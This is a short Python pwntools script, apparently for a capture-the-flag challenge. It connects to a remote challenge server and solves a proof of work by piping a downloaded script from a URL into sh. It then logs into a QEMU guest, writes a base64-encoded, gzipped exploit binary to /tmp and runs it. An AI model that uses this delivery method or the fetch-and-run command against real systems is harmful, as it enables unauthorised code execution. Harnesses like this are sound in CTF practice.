#!/usr/bin/env python3
from pwn import *
import subprocess
import gzip
import base64

context.log_level = 'info'

HOST = "34.26.243.6"
PORT = 5000

def solve_pow(challenge):
    result = subprocess.run(
        ["sh", "-c", f"curl -sSfL https://pwn.red/pow | sh -s {challenge}"],
        capture_output=True, text=True, timeout=120
    )
    return result.stdout.strip()

with open("tiny", "rb") as f:
    data = f.read()

compressed = gzip.compress(data, 9)
encoded = base64.b64encode(compressed).decode()
log.info(f"Size: {len(data)} -> {len(encoded)} b64")

io = remote(HOST, PORT)

io.recvuntil(b"sh -s ")
challenge = io.recvuntil(b"\n").decode().strip()
log.info(f"PoW: {challenge}")
io.recvuntil(b"solution: ")

solution = solve_pow(challenge)
io.sendline(solution.encode())

# Wait for login - longer timeout for QEMU boot
log.info("Waiting for boot...")
io.recvuntil(b"login: ", timeout=180)
log.info("Got login prompt")

io.sendline(b"ctf")
sleep(2)

# Wait for shell prompt - might take time
io.recvuntil(b"$ ", timeout=30)
log.info("Logged in")

# Quick commands
io.sendline(b"id")
result = io.recvuntil(b"$ ", timeout=10)
log.info(result.decode(errors='ignore').strip())

# Transfer exploit
log.info("Transferring exploit...")
cmd = f"echo '{encoded}' | base64 -d | gunzip > /tmp/e && chmod +x /tmp/e"
io.sendline(cmd.encode())
io.recvuntil(b"$ ", timeout=30)
log.info("Transfer done")

io.sendline(b"ls -la /tmp/e")
result = io.recvuntil(b"$ ", timeout=10)
log.info(result.decode(errors='ignore').strip())

# Run exploit
log.info("Running exploit...")
io.sendline(b"/tmp/e")

# Collect output
output = b""
while True:
    try:
        chunk = io.recv(1024, timeout=30)
        output += chunk
        print(chunk.decode(errors='ignore'), end='', flush=True)
        if b"$ " in output[-10:]:
            break
    except:
        break

io.close()
